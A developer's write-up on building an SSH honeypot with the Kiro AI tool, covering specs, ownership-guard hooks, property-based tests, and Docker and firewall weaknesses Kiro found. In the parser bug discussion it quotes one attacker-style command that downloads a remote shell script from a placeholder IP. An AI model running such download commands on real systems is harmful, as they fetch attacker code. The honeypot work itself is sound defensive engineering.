# How I Used Kiro

The Haunted House Honeypot is a security tool that faces the open internet, so I ran it like a real engineering project: written requirements, a design reviewed against them, architecture decisions recorded as ADRs, tests for every requirement, and a clear split of who writes what. Kiro was part of every layer of that process.

## The division of labor

| Area | Written by | Enforced by |
|---|---|---|
| `honeypot/`: SSH server, shell, virtual filesystem, command engine, recorder, haunt engine, ATT&CK tagger | Me, by hand | Kiro's `ownership-guard` hook |
| Tests (Python and Playwright) | Kiro | The `run-tests-on-save` hook |
| Dashboard API (`api/`) and frontend (`dashboard/`) | Kiro, reviewed by me | Specs and conventions |
| Infrastructure: Docker, Compose, Caddy, firewall scripts, systemd units | Kiro, reviewed by me | Specs, and verification checks run on the real server |
| Docs and specs | Kiro and me | Steering |

I wanted to own the attacker-facing code completely, because that's where a mistake becomes a real security problem. So I wrote it myself, and Kiro wrote tests that try to break it.

## Specs

The project lives in `.kiro/specs/haunted-house-honeypot/`:

- **`requirements.md`:** 113 acceptance criteria in EARS form ("WHEN … THE SYSTEM SHALL …"), grouped R1–R8: SSH behavior, the fake shell, the haunting, the LLM fallback, recording, the dashboard, identity, and abuse limits. Each one has a priority, and the ones that are true properties (for example R3.5, "the haunt level never decreases") are marked `[PBT]` for property-based testing.
- **`design.md`:** how each requirement is met: components, interfaces, data model, threat model (STRIDE across four trust boundaries), and correctness properties.
- **`tasks.md`:** the build plan, task by task, with status lines that Kiro kept up to date as it worked.

The specs were never write-once. When the code and the design disagreed, Kiro said so and I decided which one was right. More on that below.

## Steering

Three steering files (`product.md`, `tech.md`, `conventions.md` in `.kiro/steering/`) gave Kiro the project's standing rules, so I didn't have to repeat them in every prompt: what the product is and its hard safety constraints (nothing an attacker does may ever cause a real outbound connection), the tech stack, and conventions such as commit message format, "attacker text is always rendered as plain text", and "never touch `honeypot/`".

## Hooks

Four hooks in `.kiro/hooks/`, each backed by a script in `scripts/hooks/`:

| Hook | What it does |
|---|---|
| `ownership-guard` | Blocks Kiro from writing anything under `honeypot/`. It fired many times during the project, including once when Kiro tried to revert a formatter change in my file: it correctly stopped and asked me to do it. |
| `run-tests-on-save` | Runs the test suite when code changes, so regressions show up immediately. |
| `security-scan-on-save` | Runs security checks (ruff's bandit rules) on save. |
| `attack-rule-check` | Validates every MITRE ATT&CK technique ID in `honeypot/attack.py` against the canonical format (`T1234` or `T1234.567`), so a typo can't ship as a fake technique. |

The ownership guard mattered most. It turned "I want to own this code" from a promise into something the tooling enforced.

## Property-based testing

Kiro wrote Hypothesis tests for every `[PBT]` requirement: path resolution never escapes the virtual root (R2.12), sanitized terminal output contains no control sequences (R4.9), the haunt level never decreases (R3.5), and no haunting event ever repeats in a session.

Kiro also checked that these tests can fail. For the haunt-level property, it ran the test against a deliberately broken `update` that overwrote the level instead of keeping the maximum, and confirmed the test caught it. For the XSS tests, it temporarily broke text rendering and confirmed they failed. A property test that can't fail proves nothing, and Kiro made sure ours could.

## Where Kiro surprised me

These are the moments where Kiro found something I would have missed:

1. **`shlex` was splitting attacker commands apart.** With the options I'd chosen, `a@b` became three tokens, and `wget http://1.2.3.4:80/x.sh` would have been recorded broken up, which is exactly the kind of command a honeypot needs to keep intact. Kiro found it while writing parser tests, and one option (`whitespace_split=True`) fixed it while keeping every rejection.

2. **Hypothesis proved my spec wrong, not my code.** A property test generated an empty command name and broke a rule in my spec. Real bash prints `-bash: : command not found` for that, so the spec was wrong, and we fixed the spec instead of the parser.

3. **It caught the design document drifting from the code.** When I changed how the haunt engine takes time and command counts, Kiro noticed that `design.md` and `tasks.md` still described the old signature, flagged it instead of silently "fixing" either side, and asked which was right.

4. **A substring bug in a haunting event.** One event was supposed to trigger only when an attacker read `/var/log/syslog`. Kiro found that `cat /var/log/syslog.1` triggered it too, and wrote the failing cases as strict `xfail` tests that would fail loudly once I fixed it. My fix (resolving the path exactly, the same way `cat` would) also caught a case the original missed: `cat syslog` from inside `/var/log`.

5. **Docker's `internal: true` doesn't protect the host.** This was the biggest one. While building the dashboard deployment, Kiro tested whether the API container could reach the server itself, and found that connections to the network bridge got "connection refused". That means the packets *arrived at the host*. An "internal" network blocks the internet, but not the host's own services, including the admin SSH daemon. Kiro wrote a firewall script for it, set it up to run before Docker at every boot and fail closed, and documented why. After deploying, every one of those connections times out instead.

6. **Two more container escapes, found while building the egress firewall.** Docker's DNS resolver makes lookups on the host's behalf, so it bypassed the firewall rules entirely. And at boot, Docker could start the honeypot a few seconds *before* the firewall unit ran. Both were found by testing, not by reading documentation, and both are fixed and recorded in ADR-0007.

7. **It knew when to stop.** Several times, Kiro finished a task and then listed what it hadn't tested and why: "the database tests are written but have never run, because there's no `DATABASE_URL` here, so run them yourself before relying on them." That honesty is what let me trust the rest of its work.

## What I didn't use

- **MCP servers:** I didn't connect any. The project's data lives in its own PostgreSQL database, and the honeypot is deliberately cut off from every outside service.
- **The LLM fallback (R4)** is designed and specified, but not deployed. My hosting provider's approval asks me to check with them before adding any outbound integration, so the deployed honeypot makes no outbound connections at all.

## Numbers

- About 1,100 Python tests, plus 72 Playwright browser tests, run in CI, including database tests against a real PostgreSQL.
- 7 ADRs, plus amendments as the design changed.
- 4 hooks, including the ownership guard that blocked Kiro from writing to my code every time it tried.